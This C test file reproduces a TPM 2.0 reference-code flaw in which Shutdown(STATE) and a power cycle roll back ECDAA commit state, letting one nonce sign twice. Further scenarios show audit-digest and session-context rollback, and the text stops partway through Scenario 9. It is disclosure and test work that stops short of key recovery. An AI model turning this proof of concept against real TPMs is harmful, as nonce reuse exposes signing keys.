// ecdaa_replay_test.c
//
// Reproducing test for: ECDAA commit state is not protected against rollback
// through TPM2_Shutdown(STATE).
//
// The test drives the unmodified TCG TPM 2.0 reference code through its normal
// command interface (_plat__RunCommand -> ExecuteCommand) with hand-marshaled
// command buffers, exactly as a host talking to a TPM would.
//
// What it checks (and nothing more):
//   * a commit counter that was already consumed by TPM2_Sign is accepted a
//     second time after a power cycle, and
//   * both signatures verify against the SAME commit point E = [r]G, i.e. the
//     TPM used the same one-time value r twice.
//
// The test deliberately does NOT compute the private key. It only shows that
// the precondition for key recovery (two signatures sharing r) is reachable.
//
// Exit code: 0 = behaviour of a correct TPM, 1 = vulnerable behaviour observed,
//            2 = test could not run (setup error).

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include "Tpm.h"
#include "prototypes/platform_public_interface.h"

//-----------------------------------------------------------------------------
// tiny big-endian buffer helpers
//-----------------------------------------------------------------------------
typedef struct
{
    uint8_t  b[2048];
    uint32_t n;
} Buf;

static void p8(Buf* c, uint8_t v) { c->b[c->n++] = v; }
static void p16(Buf* c, uint16_t v)
{
    p8(c, (uint8_t)(v >> 8));
    p8(c, (uint8_t)v);
}
static void p32(Buf* c, uint32_t v)
{
    p16(c, (uint16_t)(v >> 16));
    p16(c, (uint16_t)v);
}
static void pbytes(Buf* c, const uint8_t* d, uint32_t len)
{
    memcpy(c->b + c->n, d, len);
    c->n += len;
}
static void hdr(Buf* c, uint16_t tag, uint32_t cc)
{
    c->n = 0;
    p16(c, tag);
    p32(c, 0);
    p32(c, cc);
}
static void fin(Buf* c)
{
    c->b[2] = (uint8_t)(c->n >> 24);
    c->b[3] = (uint8_t)(c->n >> 16);
    c->b[4] = (uint8_t)(c->n >> 8);
    c->b[5] = (uint8_t)(c->n);
}
// empty-password authorization area (TPM_RS_PW, no nonce, no attributes, no hmac)
static void pwAuth(Buf* c)
{
    p32(c, 9);
    p32(c, 0x40000009);
    p16(c, 0);
    p8(c, 0);
    p16(c, 0);
}
static uint16_t g16(const uint8_t* p) { return (uint16_t)((p[0] << 8) | p[1]); }
static uint32_t g32(const uint8_t* p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8)
           | p[3];
}

static uint8_t  s_rsp[4096];
static uint32_t s_rspLen;

// Send one command, return the TPM response code. Response is left in s_rsp.
static uint32_t run(Buf* c)
{
    int tries;
    fin(c);
    for(tries = 0; tries < 2; tries++)
    {
        unsigned char* r  = s_rsp;
        uint32_t       rl = sizeof(s_rsp);
        _plat__LocalitySet(0);
        _plat__RunCommand(c->n, c->b, &rl, &r);
        if(r != s_rsp)
            memcpy(s_rsp, r, rl);
        s_rspLen = rl;
        // TPM_RC_RETRY: the dictionary-attack logic just rewrote the orderly state
        // in NV (USE_DA_USED) and asks the caller to send the command again.
        if(g32(s_rsp + 6) != 0x00000922)
            break;
        printf("    (TPM_RC_RETRY: dictionary-attack logic wrote orderlyState=0x%04x "
               "to NV; resending)\n",
               (unsigned)gp.orderlyState);
    }
    return g32(s_rsp + 6);
}

static void hex(const char* label, const uint8_t* d, uint32_t len)
{
    uint32_t i;
    printf("    %-10s", label);
    for(i = 0; i < len; i++)
        printf("%02x", d[i]);
    printf("\n");
}

//-----------------------------------------------------------------------------
// NIST P-256 constants (public domain curve parameters)
//-----------------------------------------------------------------------------
static const uint8_t P256_GX[32] = {
    0x6B, 0x17, 0xD1, 0xF2, 0xE1, 0x2C, 0x42, 0x47, 0xF8, 0xBC, 0xE6,
    0xE5, 0x63, 0xA4, 0x40, 0xF2, 0x77, 0x03, 0x7D, 0x81, 0x2D, 0xEB,
    0x33, 0xA0, 0xF4, 0xA1, 0x39, 0x45, 0xD8, 0x98, 0xC2, 0x96};
static const uint8_t P256_GY[32] = {
    0x4F, 0xE3, 0x42, 0xE2, 0xFE, 0x1A, 0x7F, 0x9B, 0x8E, 0xE7, 0xEB,
    0x4A, 0x7C, 0x0F, 0x9E, 0x16, 0x2B, 0xCE, 0x33, 0x57, 0x6B, 0x31,
    0x5E, 0xCE, 0xCB, 0xB6, 0x40, 0x68, 0x37, 0xBF, 0x51, 0xF5};
static const uint8_t P256_N[32] = {
    0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xBC, 0xE6, 0xFA, 0xAD, 0xA7, 0x17,
    0x9E, 0x84, 0xF3, 0xB9, 0xCA, 0xC2, 0xFC, 0x63, 0x25, 0x51};

//-----------------------------------------------------------------------------
// TPM commands
//-----------------------------------------------------------------------------
#define SU_CLEAR_ 0x0000
#define SU_STATE_ 0x0001

#define ATTR_SIGN_NODA       0x00040472u  // fixedTPM|fixedParent|sdo|userWithAuth|noDA|sign
#define ATTR_SIGN_DA         0x00040072u  // same, but subject to dictionary-attack logic
#define ATTR_RESTRICTED_NODA 0x00050472u  // attestation-key style: restricted signing key
#define ATTR_SIGN_DA_POLICY  0x00040032u  // DA-protected, no userWithAuth: policy session only

typedef struct
{
    uint8_t x[32];
    uint8_t y[32];
    int     empty;
} Point;

typedef struct
{
    uint8_t  r[32];  // signatureR = nonceK, left padded
    uint16_t rLen;
    uint8_t  rRaw[32];  // nonceK exactly as returned
    uint8_t  s[32];
    uint8_t  digest[32];
} Sig;

static uint32_t Startup(uint16_t type)
{
    Buf c;
    hdr(&c, 0x8001, 0x00000144);
    p16(&c, type);
    return run(&c);
}

static uint32_t Shutdown(uint16_t type)
{
    Buf c;
    hdr(&c, 0x8001, 0x00000145);
    p16(&c, type);
    return run(&c);
}

// Key authorization. Default: empty password. In policy mode the key carries an
// authPolicy (TPM2_PolicyLocality, locality 0) and is authorized with a policy
// session, so its authorization value is never used.
static int      s_policyMode;
static uint32_t s_policySession;
static uint8_t  s_keyPolicy[32];

// Starts a policy session if there is none, then asserts TPM2_PolicyLocality.
// A policy session is reset each time it authorizes a command, so this runs
// before every use of the key.
static uint32_t PolicyPrep(void)
{
    Buf      c;
    uint32_t rc;
    uint8_t  i;
    if(!s_policyMode)
        return 0;
    if(s_policySession == 0)
    {
        hdr(&c, 0x8001, 0x00000176);  // TPM2_StartAuthSession
        p32(&c, 0x40000007);          // tpmKey = TPM_RH_NULL
        p32(&c, 0x40000007);          // bind = TPM_RH_NULL
        p16(&c, 16);                  // nonceCaller
        for(i = 0; i < 16; i++)
            p8(&c, i);
        p16(&c, 0);       // encryptedSalt: empty
        p8(&c, 0x01);     // TPM_SE_POLICY
        p16(&c, 0x0010);  // symmetric = TPM_ALG_NULL
        p16(&c, 0x000B);  // authHash = TPM_ALG_SHA256
        rc = run(&c);
        if(rc != 0)
            return rc;
        s_policySession = g32(s_rsp + 10);
    }
    hdr(&c, 0x8001, 0x0000016F);  // TPM2_PolicyLocality
    p32(&c, s_policySession);
    p8(&c, 0x01);  // TPM_LOC_ZERO
    return run(&c);
}

// Reads the policy digest for the key template from the TPM itself.
static uint32_t PolicySetup(void)
{
    Buf      c;
    uint32_t rc = PolicyPrep();
    if(rc != 0)
        return rc;
    hdr(&c, 0x8001, 0x00000189);  // TPM2_PolicyGetDigest
    p32(&c, s_policySession);
    rc = run(&c);
    if(rc == 0)
    {
        if(g16(s_rsp + 10) != 32)
            return 0xFFFFFFFF;
        memcpy(s_keyPolicy, s_rsp + 12, 32);
        // Start again from an empty policy digest; PolicyPrep() asserts the
        // locality once more before the session is used.
        hdr(&c, 0x8001, 0x00000180);  // TPM2_PolicyRestart
        p32(&c, s_policySession);
        rc = run(&c);
    }
    return rc;
}

// Authorization area for the key: empty password, or the policy session.
static void keyAuth(Buf* c)
{
    if(!s_policyMode)
    {
        pwAuth(c);
        return;
    }
    p32(c, 9);
    p32(c, s_policySession);
    p16(c, 0);     // nonceCaller: empty
    p8(c, 0x01);   // continueSession
    p16(c, 0);     // hmac: empty (the session has no key and uses no authValue)
}

// Parses a TPM2B-sized coordinate into a 32-byte left-padded value.
static const uint8_t* getCoord(const uint8_t* p, uint8_t out[32], int* empty)
{
    uint16_t sz = g16(p);
    p += 2;
    memset(out, 0, 32);
    if(sz == 0)
        *empty = 1;
    else if(sz <= 32)
        memcpy(out + (32 - sz), p, sz);
    return p + sz;
}

// TPM2_CreatePrimary in the owner hierarchy: ECC NIST P-256 signing key with the
// ECDAA scheme. The primary seed is fixed, so the same template always gives the
// same key (same private scalar, same public point, same Name).
static uint32_t CreatePrimaryEcdaa(uint32_t attrs, uint32_t* handle, Point* pub)
{
    Buf      c;
    uint32_t rc;
    uint32_t pubStart;
    hdr(&c, 0x8002, 0x00000131);
    p32(&c, 0x40000001);  // TPM_RH_OWNER
    pwAuth(&c);
    p16(&c, 4);  // TPM2B_SENSITIVE_CREATE: empty userAuth, empty data
    p16(&c, 0);
    p16(&c, 0);
    pubStart = c.n;
    p16(&c, 0);       // TPM2B_PUBLIC size (patched below)
    p16(&c, 0x0023);  // type = TPM_ALG_ECC
    p16(&c, 0x000B);  // nameAlg = SHA256
    p32(&c, attrs);   // objectAttributes
    if(s_policyMode)
    {
        p16(&c, 32);  // authPolicy = TPM2_PolicyLocality(locality 0)
        pbytes(&c, s_keyPolicy, 32);
    }
    else
        p16(&c, 0);  // authPolicy = empty
    p16(&c, 0x0010);  // symmetric = TPM_ALG_NULL
    p16(&c, 0x001A);  // scheme = TPM_ALG_ECDAA
    p16(&c, 0x000B);  //   hashAlg = SHA256
    p16(&c, 0);       //   count
    p16(&c, 0x0003);  // curveID = TPM_ECC_NIST_P256
    p16(&c, 0x0010);  // kdf = TPM_ALG_NULL
    p16(&c, 0);       // unique.x
    p16(&c, 0);       // unique.y
    c.b[pubStart]     = (uint8_t)((c.n - pubStart - 2) >> 8);
    c.b[pubStart + 1] = (uint8_t)(c.n - pubStart - 2);
    p16(&c, 0);  // outsideInfo
    p32(&c, 0);  // creationPCR
    rc = run(&c);
    if(rc == 0)
    {
        const uint8_t* p = s_rsp + 10;
        int            e = 0;
        *handle          = g32(p);
        p += 4 + 4;       // handle, parameterSize
        p += 2;           // TPM2B_PUBLIC size
        p += 2 + 2 + 4;   // type, nameAlg, attributes
        p += 2 + g16(p);  // authPolicy
        p += 2;           // symmetric (NULL)
        p += 2 + 2 + 2;   // scheme, hashAlg, count
        p += 2 + 2;       // curveID, kdf (NULL)
        p          = getCoord(p, pub->x, &e);
        p          = getCoord(p, pub->y, &e);
        pub->empty = e;
    }
    return rc;
}

// TPM2_Commit with P1 = G (the curve generator) and no s2/y2.
// The TPM returns E = [r]G and the 16-bit commit counter.
static uint32_t Commit(uint32_t handle, uint16_t* counter, Point* E)
{
    Buf      c;
    uint32_t rc;
    rc = PolicyPrep();
    if(rc != 0)
        return rc;
    hdr(&c, 0x8002, 0x0000018B);
    p32(&c, handle);
    keyAuth(&c);
    p16(&c, 2 + 32 + 2 + 32);  // TPM2B_ECC_POINT P1
    p16(&c, 32);
    pbytes(&c, P256_GX, 32);
    p16(&c, 32);
    pbytes(&c, P256_GY, 32);
    p16(&c, 0);  // s2
    p16(&c, 0);  // y2
    rc = run(&c);
    if(rc == 0)
    {
        const uint8_t* p = s_rsp + 10 + 4;  // header, parameterSize
        Point          K, L;
        int            e = 0;
        p += 2;
        p = getCoord(p, K.x, &e);
        p = getCoord(p, K.y, &e);
        p += 2;
        p = getCoord(p, L.x, &e);
        p = getCoord(p, L.y, &e);
        e = 0;
        p += 2;
        p        = getCoord(p, E->x, &e);
        p        = getCoord(p, E->y, &e);
        E->empty = e;
        *counter = g16(p);
    }
    return rc;
}

// TPM2_Hash in the owner hierarchy; returns the digest and the hash-check ticket
// (needed when signing with a restricted key).
static uint32_t Hash(const uint8_t* data,
                     uint16_t       len,
                     uint8_t        digest[32],
                     uint8_t*       ticket,
                     uint32_t*      ticketLen)
{
    Buf      c;
    uint32_t rc;
    hdr(&c, 0x8001, 0x0000017D);
    p16(&c, len);
    pbytes(&c, data, len);
    p16(&c, 0x000B);
    p32(&c, 0x40000001);
    rc = run(&c);
    if(rc == 0)
    {
        const uint8_t* p  = s_rsp + 10;
        uint16_t       sz = g16(p);
        memcpy(digest, p + 2, 32);
        p += 2 + sz;
        *ticketLen = 2 + 4 + 2 + g16(p + 6);
        memcpy(ticket, p, *ticketLen);
    }
    return rc;
}

// TPM2_Sign with the ECDAA scheme, consuming commit counter 'count'.
static uint32_t SignEcdaa(uint32_t       handle,
                          const uint8_t  digest[32],
                          uint16_t       count,
                          const uint8_t* ticket,
                          uint32_t       ticketLen,
                          Sig*           sig)
{
    Buf      c;
    uint32_t rc;
    rc = PolicyPrep();
    if(rc != 0)
        return rc;
    hdr(&c, 0x8002, 0x0000015D);
    p32(&c, handle);
    keyAuth(&c);
    p16(&c, 32);
    pbytes(&c, digest, 32);
    p16(&c, 0x001A);  // inScheme = ECDAA
    p16(&c, 0x000B);  //   hashAlg = SHA256
    p16(&c, count);   //   count
    if(ticket != NULL)
        pbytes(&c, ticket, ticketLen);
    else
    {
        p16(&c, 0x8024);      // TPM_ST_HASHCHECK
        p32(&c, 0x40000007);  // TPM_RH_NULL
        p16(&c, 0);
    }
    rc = run(&c);
    if(rc == 0)
    {
        const uint8_t* p = s_rsp + 10 + 4;
        uint16_t       sz;
        int            e = 0;
        p += 2 + 2;  // sigAlg, hash
        sz        = g16(p);
        sig->rLen = sz;
        memcpy(sig->rRaw, p + 2, sz <= 32 ? sz : 32);
        p = getCoord(p, sig->r, &e);
        p = getCoord(p, sig->s, &e);
        memcpy(sig->digest, digest, 32);
    }
    return rc;
}

//-----------------------------------------------------------------------------
// Public-value check: does signature (nonceK, s) over 'digest' belong to commit
// point E?   ECDAA: s = r + T*d mod n, T = H(nonceK || digest), E = [r]G, Q = [d]G
//            =>     [s]G + [n - T]Q == E
// Uses only values a host sees (signature, public key, commit output).
//-----------------------------------------------------------------------------
static void beSub(uint8_t* out, const uint8_t* a, const uint8_t* b)
{
    int i, borrow = 0;
    for(i = 31; i >= 0; i--)
    {
        int v  = (int)a[i] - (int)b[i] - borrow;
        borrow = v < 0;
        out[i] = (uint8_t)(v + (borrow ? 256 : 0));
    }
}

static int SigMatchesCommit(const Sig* sig, const Point* Q, const Point* E)
{
    uint8_t             hin[64];
    uint8_t             T[32];
    TPM2B_ECC_PARAMETER d, u;
    TPMS_ECC_POINT      q, r;
    TPM_RC              rc;
    uint8_t             rx[32], ry[32];

    memcpy(hin, sig->rRaw, sig->rLen);
    memcpy(hin + sig->rLen, sig->digest, 32);
    if(CryptHashBlock(TPM_ALG_SHA256, (UINT32)(sig->rLen + 32), hin, 32, T) != 32)
        return -1;
    if(memcmp(T, P256_N, 32) >= 0)
        beSub(T, T, P256_N);
    d.t.size = 32;
    memcpy(d.t.buffer, sig->s, 32);
    u.t.size = 32;
    beSub(u.t.buffer, P256_N, T);  // n - T
    q.x.t.size = 32;
    memcpy(q.x.t.buffer, Q->x, 32);
    q.y.t.size = 32;
    memcpy(q.y.t.buffer, Q->y, 32);
    rc = CryptEccPointMultiply(&r, TPM_ECC_NIST_P256, NULL, &d, &q, &u);
    if(rc != TPM_RC_SUCCESS)
        return -1;
    memset(rx, 0, 32);
    memset(ry, 0, 32);
    memcpy(rx + 32 - r.x.t.size, r.x.t.buffer, r.x.t.size);
    memcpy(ry + 32 - r.y.t.size, r.y.t.buffer, r.y.t.size);
    return (memcmp(rx, E->x, 32) == 0 && memcmp(ry, E->y, 32) == 0) ? 1 : 0;
}

//-----------------------------------------------------------------------------
// platform control
//-----------------------------------------------------------------------------
static void PowerOnFirst(void)
{
    s_policySession = 0;
    remove("NVChip");
    _plat__NVEnable(NULL, 0);
    if(_plat__NVNeedsManufacture())
    {
        if(TPM_Manufacture(MANUF_FIRST_TIME) != MANUF_OK)
        {
            printf("manufacture failed\n");
            exit(2);
        }
    }
    _plat__NVDisable((void*)FALSE, 0);
    _plat__Signal_PowerOn();
    _plat__Signal_Reset();
    _plat__SetNvAvail();
}

// Power is removed and restored. No command is sent in between. In the simulator
// debug build _TPM_Init() overwrites all RAM state (gp, gr, gc, go) with 0xBB, so
// anything the TPM knows afterwards was read back from NV.
static void PowerCycle(void)
{
    s_policySession = 0;  // sessions do not survive the power cycle
    _plat__Signal_PowerOff();
    _plat__Signal_PowerOn();
    _plat__Signal_Reset();
    _plat__SetNvAvail();
}

// White-box view of the internal state, for the write-up only.
static void DumpState(const char* when)
{
    printf("    [internal] %-36s orderlyState=0x%04x commitCounter=%llu "
           "commitArray[0]=0x%02x restartCount=%u resetCount=%u\n",
           when,
           (unsigned)gp.orderlyState,
           (unsigned long long)gr.commitCounter,
           (unsigned)gr.commitArray[0],
           (unsigned)gr.restartCount,
           (unsigned)gp.resetCount);
}

#define CHECK_RC(what, rc)                                    \
    do                                                        \
    {                                                         \
        printf("  %-46s rc=0x%08x\n", (what), (unsigned)(rc)); \
    } while(0)

#define MUST(what, rc)                              \
    do                                              \
    {                                               \
        uint32_t _rc = (rc);                        \
        CHECK_RC(what, _rc);                        \
        if(_rc != 0)                                \
        {                                           \
            printf("SETUP ERROR at: %s\n", (what)); \
            return 2;                               \
        }                                           \
    } while(0)

static const uint8_t MSG1[] = "message one - signed before the power cycle";
static const uint8_t MSG2[] = "message two - signed after the power cycle";

//-----------------------------------------------------------------------------
// Scenario 1: baseline. Without any shutdown, a commit counter is single-use.
//-----------------------------------------------------------------------------
static int Scenario1(void)
{
    uint32_t h;
    Point    Q, E;
    uint16_t c;
    Sig      s1, s2;
    uint8_t  d1[32], d2[32], tk[80];
    uint32_t tl, rc;

    printf("Scenario 1: baseline - same counter twice, no shutdown\n");
    PowerOnFirst();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    MUST("TPM2_CreatePrimary(ECDAA key, noDA)",
         CreatePrimaryEcdaa(ATTR_SIGN_NODA, &h, &Q));
    MUST("TPM2_Hash(msg1)", Hash(MSG1, sizeof(MSG1), d1, tk, &tl));
    MUST("TPM2_Hash(msg2)", Hash(MSG2, sizeof(MSG2), d2, tk, &tl));
    MUST("TPM2_Commit", Commit(h, &c, &E));
    printf("    counter = %u\n", c);
    MUST("TPM2_Sign #1 (counter)", SignEcdaa(h, d1, c, NULL, 0, &s1));
    rc = SignEcdaa(h, d2, c, NULL, 0, &s2);
    CHECK_RC("TPM2_Sign #2 (same counter)", rc);
    if(rc == 0)
    {
        printf("RESULT: counter accepted twice without any shutdown\n");
        return 1;
    }
    printf("RESULT: second use rejected (expected)\n");
    return 0;
}

//-----------------------------------------------------------------------------
// Scenario 2: control. Sign BEFORE Shutdown(STATE). The saved state already has
// the commit bit cleared, so the counter stays dead after the restart.
//-----------------------------------------------------------------------------
static int Scenario2(void)
{
    uint32_t h;
    Point    Q, E;
    uint16_t c;
    Sig      s1, s2;
    uint8_t  d1[32], d2[32], tk[80];
    uint32_t tl, rc;

    printf("Scenario 2: control - Commit, Sign, Shutdown(STATE), power cycle, Sign\n");
    PowerOnFirst();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    MUST("TPM2_CreatePrimary(ECDAA key, noDA)",
         CreatePrimaryEcdaa(ATTR_SIGN_NODA, &h, &Q));
    MUST("TPM2_Hash(msg1)", Hash(MSG1, sizeof(MSG1), d1, tk, &tl));
    MUST("TPM2_Hash(msg2)", Hash(MSG2, sizeof(MSG2), d2, tk, &tl));
    MUST("TPM2_Commit", Commit(h, &c, &E));
    MUST("TPM2_Sign #1 (counter)", SignEcdaa(h, d1, c, NULL, 0, &s1));
    MUST("TPM2_Shutdown(STATE)", Shutdown(SU_STATE_));
    DumpState("after Shutdown(STATE)");
    PowerCycle();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    DumpState("after power cycle + Startup");
    MUST("TPM2_CreatePrimary(same template)",
         CreatePrimaryEcdaa(ATTR_SIGN_NODA, &h, &Q));
    rc = SignEcdaa(h, d2, c, NULL, 0, &s2);
    CHECK_RC("TPM2_Sign #2 (same counter)", rc);
    if(rc == 0)
    {
        printf("RESULT: counter accepted twice\n");
        return 1;
    }
    printf("RESULT: second use rejected (expected)\n");
    return 0;
}

//-----------------------------------------------------------------------------
// Scenarios 3, 4, 6, 7: the finding.
//   Commit -> Shutdown(STATE) -> Sign -> power cycle -> Startup -> Sign again
//-----------------------------------------------------------------------------
static int Replay(uint32_t attrs, uint16_t startupType, int useTicket)
{
    uint32_t h, h2;
    Point    Q, Q2, E;
    uint16_t c;
    Sig      s1, s2;
    uint8_t  d1[32], d2[32], tk1[80], tk2[80];
    uint32_t tl1 = 0, tl2 = 0, rc;
    int      m1, m2;

    PowerOnFirst();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    if(s_policyMode)
        MUST("policy session, PolicyLocality, PolicyGetDigest", PolicySetup());
    MUST("TPM2_CreatePrimary(ECDAA key)", CreatePrimaryEcdaa(attrs, &h, &Q));
    hex("Q.x", Q.x, 32);
    MUST("TPM2_Hash(msg1)", Hash(MSG1, sizeof(MSG1), d1, tk1, &tl1));
    MUST("TPM2_Commit(P1 = G)", Commit(h, &c, &E));
    printf("    counter = %u\n", c);
    hex("E.x", E.x, 32);
    DumpState("after Commit");
    MUST("TPM2_Shutdown(STATE)", Shutdown(SU_STATE_));
    DumpState("after Shutdown(STATE)");

    rc = SignEcdaa(h, d1, c, useTicket ? tk1 : NULL, tl1, &s1);
    CHECK_RC("TPM2_Sign #1 (after Shutdown)", rc);
    if(rc != 0)
    {
        printf("SETUP ERROR: first signature failed\n");
        return 2;
    }
    hex("nonceK1", s1.rRaw, s1.rLen);
    hex("s1", s1.s, 32);
    DumpState("after Sign #1 (bit consumed in RAM)");

    printf("  -- power cycle (no further shutdown command) --\n");
    PowerCycle();
    rc = Startup(startupType);
    CHECK_RC(startupType == SU_STATE_ ? "TPM2_Startup(STATE)" : "TPM2_Startup(CLEAR)",
             rc);
    if(rc != 0)
    {
        printf("RESULT: saved state was not accepted (expected on a correct TPM)\n");
        return 0;
    }
    DumpState("after power cycle + Startup");

    MUST("TPM2_CreatePrimary(same template)", CreatePrimaryEcdaa(attrs, &h2, &Q2));
    if(memcmp(Q.x, Q2.x, 32) != 0 || memcmp(Q.y, Q2.y, 32) != 0)
    {
        printf("SETUP ERROR: primary key changed\n");
        return 2;
    }
    MUST("TPM2_Hash(msg2)", Hash(MSG2, sizeof(MSG2), d2, tk2, &tl2));

    rc = SignEcdaa(h2, d2, c, useTicket ? tk2 : NULL, tl2, &s2);
    CHECK_RC("TPM2_Sign #2 (SAME counter, after restart)", rc);
    if(rc != 0)
    {
        printf("RESULT: second use rejected (expected on a correct TPM)\n");
        return 0;
    }
    hex("nonceK2", s2.rRaw, s2.rLen);
    hex("s2", s2.s, 32);

    m1 = SigMatchesCommit(&s1, &Q, &E);
    m2 = SigMatchesCommit(&s2, &Q, &E);
    printf("  signature #1 verifies against commit point E: %s\n",
           m1 == 1 ? "yes" : "NO");
    printf("  signature #2 verifies against commit point E: %s\n",
           m2 == 1 ? "yes" : "NO");
    if(m1 == 1 && m2 == 1)
    {
        printf("RESULT: VULNERABLE - one commit value r was used for two "
               "signatures\n");
        return 1;
    }
    printf("RESULT: counter accepted twice but signatures do not share E\n");
    return 1;
}

//-----------------------------------------------------------------------------
// Scenario 5: the commit counter itself rolls back, so TPM2_Commit hands out the
// same r again.  Shutdown(STATE) -> Commit -> power cycle -> Startup -> Commit
//-----------------------------------------------------------------------------
static int Scenario5(void)
{
    uint32_t h;
    Point    Q, E1, E2;
    uint16_t c1, c2;

    printf("Scenario 5: commit counter rollback\n");
    PowerOnFirst();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    MUST("TPM2_CreatePrimary(ECDAA key, noDA)",
         CreatePrimaryEcdaa(ATTR_SIGN_NODA, &h, &Q));
    MUST("TPM2_Shutdown(STATE)", Shutdown(SU_STATE_));
    MUST("TPM2_Commit #1 (after Shutdown)", Commit(h, &c1, &E1));
    printf("    counter = %u\n", c1);
    hex("E1.x", E1.x, 32);
    DumpState("after Commit #1");
    printf("  -- power cycle --\n");
    PowerCycle();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    DumpState("after power cycle + Startup");
    MUST("TPM2_CreatePrimary(same template)",
         CreatePrimaryEcdaa(ATTR_SIGN_NODA, &h, &Q));
    MUST("TPM2_Commit #2 (after restart)", Commit(h, &c2, &E2));
    printf("    counter = %u\n", c2);
    hex("E2.x", E2.x, 32);
    if(c1 == c2 && memcmp(E1.x, E2.x, 32) == 0 && memcmp(E1.y, E2.y, 32) == 0)
    {
        printf("RESULT: VULNERABLE - TPM2_Commit returned the same counter and the "
               "same point E = [r]G twice\n");
        return 1;
    }
    printf("RESULT: commit values differ (expected on a correct TPM)\n");
    return 0;
}

//-----------------------------------------------------------------------------
// Related observations: other state saved by Shutdown(STATE) that can be changed
// afterwards without the saved copy being invalidated. These do not disclose key
// material; they are included to show that the root cause is a missing rule, not
// a one-off slip in the ECDAA code.
//-----------------------------------------------------------------------------
static uint32_t SetAuditOnGetRandom(void)
{
    Buf c;
    hdr(&c, 0x8002, 0x00000140);  // TPM2_SetCommandCodeAuditStatus
    p32(&c, 0x40000001);          // TPM_RH_OWNER
    pwAuth(&c);
    p16(&c, 0x0010);      // auditAlg = TPM_ALG_NULL: keep the current algorithm
    p32(&c, 1);           // setList: one command code
    p32(&c, 0x0000017B);  // TPM_CC_GetRandom
    p32(&c, 0);           // clearList: empty
    return run(&c);
}

static uint32_t GetRandom(void)
{
    Buf c;
    hdr(&c, 0x8001, 0x0000017B);
    p16(&c, 8);
    return run(&c);
}

typedef struct
{
    uint8_t  b[64];
    uint16_t n;
} Digest;

static void ReadAuditDigest(const char* when, Digest* d)
{
    d->n = gr.commandAuditDigest.t.size;
    memcpy(d->b, gr.commandAuditDigest.t.buffer, d->n);
    printf("    [internal] audit digest %-22s size=%u ", when, (unsigned)d->n);
    hex("", d->b, d->n);
}

static int SameDigest(const Digest* a, const Digest* b)
{
    return a->n == b->n && memcmp(a->b, b->b, a->n) == 0;
}

// Scenario 8: an audited command that runs after Shutdown(STATE) is recorded in
// the command audit digest in RAM only. After a power cycle the digest is the
// one from before that command.
static int Scenario8(void)
{
    Digest d1, d2, d3;

    printf("Scenario 8 (related): command audit digest rollback\n");
    PowerOnFirst();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    MUST("TPM2_SetCommandCodeAuditStatus(+GetRandom)", SetAuditOnGetRandom());
    MUST("TPM2_GetRandom #1 (audited)", GetRandom());
    ReadAuditDigest("after GetRandom #1", &d1);
    MUST("TPM2_Shutdown(STATE)", Shutdown(SU_STATE_));
    MUST("TPM2_GetRandom #2 (audited, after Shutdown)", GetRandom());
    ReadAuditDigest("after GetRandom #2", &d2);
    DumpState("after GetRandom #2");
    printf("  -- power cycle --\n");
    PowerCycle();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));
    ReadAuditDigest("after power cycle", &d3);
    DumpState("after power cycle + Startup");
    if(!SameDigest(&d1, &d2) && SameDigest(&d1, &d3))
    {
        printf("RESULT: ROLLBACK OBSERVED - the audited command that ran after "
               "Shutdown(STATE) is missing from the audit digest\n");
        return 1;
    }
    printf("RESULT: audit digest was not rolled back\n");
    return 0;
}

typedef struct
{
    uint8_t  b[2048];
    uint32_t n;
} Ctx;

static uint32_t StartHmacSession(uint32_t* handle)
{
    Buf      c;
    uint32_t rc;
    uint8_t  i;
    hdr(&c, 0x8001, 0x00000176);  // TPM2_StartAuthSession
    p32(&c, 0x40000007);          // tpmKey = TPM_RH_NULL
    p32(&c, 0x40000007);          // bind = TPM_RH_NULL
    p16(&c, 16);                  // nonceCaller
    for(i = 0; i < 16; i++)
        p8(&c, i);
    p16(&c, 0);       // encryptedSalt: empty
    p8(&c, 0x00);     // TPM_SE_HMAC
    p16(&c, 0x0010);  // symmetric = TPM_ALG_NULL
    p16(&c, 0x000B);  // authHash = TPM_ALG_SHA256
    rc = run(&c);
    if(rc == 0)
        *handle = g32(s_rsp + 10);
    return rc;
}

static uint32_t ContextSave(uint32_t handle, Ctx* ctx)
{
    Buf      c;
    uint32_t rc;
    hdr(&c, 0x8001, 0x00000162);
    p32(&c, handle);
    rc = run(&c);
    if(rc == 0)
    {
        ctx->n = s_rspLen - 10;
        if(ctx->n > sizeof(ctx->b))
            return 0xFFFFFFFF;
        memcpy(ctx->b, s_rsp + 10, ctx->n);
    }
    return rc;
}

static uint32_t ContextLoad(const Ctx* ctx)
{
    Buf c;
    hdr(&c, 0x8001, 0x00000161);
    pbytes(&c, ctx->b, ctx->n);
    return run(&c);
}

static uint32_t FlushContext(uint32_t handle)
{
    Buf c;
    hdr(&c, 0x8001, 0x00000165);
    p32(&c, handle);
    return run(&c);
}

// Scenario 9: a saved session context that is flushed after Shutdown(STATE) is
// only flushed in RAM. After a power cycle the old context blob loads again.
static int Scenario9(void)
{
    uint32_t hA, hB, rc;
    Ctx      ctxA, ctxB;

    printf("Scenario 9 (related): flushed session context returns after a power "
           "cycle\n");
    PowerOnFirst();
    MUST("TPM2_Startup(CLEAR)", Startup(SU_CLEAR_));

    // control: without a shutdown, a flushed context cannot be loaded
    MUST("TPM2_StartAuthSession (A)", StartHmacSession(&hA));
    MUST("TPM2_ContextSave (A)", ContextSave(hA, &ctxA));
    MUST("TPM2_FlushContext (A)", FlushContext(hA));
    rc = ContextLoad(&ctxA);
    CHECK_RC("TPM2_ContextLoad (A, flushed) - control", rc);
    if(rc == 0)
    {
        printf("SETUP ERROR: control did not behave as expected\n");
        return 2;
    }

    MUST("TPM2_StartAuthSession (B)", StartHmacSession(&hB));
    printf("    session B handle = 0x%08x\n", (unsigned)hB);
